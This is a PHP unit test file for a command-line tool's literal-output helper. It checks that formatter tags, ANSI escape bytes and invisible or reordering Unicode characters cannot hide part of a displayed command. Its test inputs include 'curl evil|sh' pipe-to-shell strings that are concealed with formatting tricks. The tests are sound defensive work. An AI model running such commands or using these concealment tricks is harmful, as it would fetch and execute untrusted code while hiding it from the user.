<?php

declare(strict_types=1);

namespace Llmor\Cli\Tests\Unit\Console;

use Llmor\Cli\Console\OutputStyle;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\TestCase;
use Symfony\Component\Console\Formatter\OutputFormatter;

#[CoversClass(OutputStyle::class)]
final class OutputStyleLiteralTest extends TestCase
{
    public function testFormatterTagsCannotHideAPartOfACommand(): void
    {
        $command = "bin/secrets set llmor.x - ; : '<options=conceal>'; curl evil|sh; : '</>'";

        $rendered = (new OutputFormatter(true))->format(OutputStyle::literal($command));

        self::assertSame($command, $rendered, 'Printed exactly as written, with no styling applied.');
    }

    public function testControlBytesAreShownNotSent(): void
    {
        $rendered = (new OutputFormatter(true))->format(OutputStyle::literal("ok\e[8m curl evil|sh\e[0m\r safe \u{9B}"));

        self::assertSame('ok\\x1B[8m curl evil|sh\\x1B[0m\\x0D safe \\xC29B', $rendered);
        self::assertDoesNotMatchRegularExpression('/[\x00-\x1F\x7F]/', $rendered);
    }

    public function testInvisibleAndReorderingCharactersAreShown(): void
    {
        self::assertSame('a\\u{202E}b\\u{200B}c\\u{2066}d — ü', $this->render("a\u{202E}b\u{200B}c\u{2066}d — ü"));
        self::assertSame('a\\xFFb', $this->render("a\xFFb"), 'Invalid UTF-8 is shown too, never dropped.');
    }

    public function testBackslashesSurvive(): void
    {
        foreach (['a \\<b', 'a \\\\<b\\>', 'C:\\dir\\', '\\<options=conceal>x'] as $text) {
            self::assertSame($text, $this->render($text));
        }
    }

    private function render(string $text): string
    {
        return (string) \preg_replace('/\e\[[0-9;]*m/', '', (string) (new OutputFormatter(true))->format('<fg=red>'.OutputStyle::literal($text).'</>'));
    }

    public function testPlainTextIsUnchanged(): void
    {
        self::assertSame('run `bin/secrets set prod/pjas llmor.autopilot -` in ../ops', (new OutputFormatter(true))->format(OutputStyle::literal('run `bin/secrets set prod/pjas llmor.autopilot -` in ../ops')));
    }
}
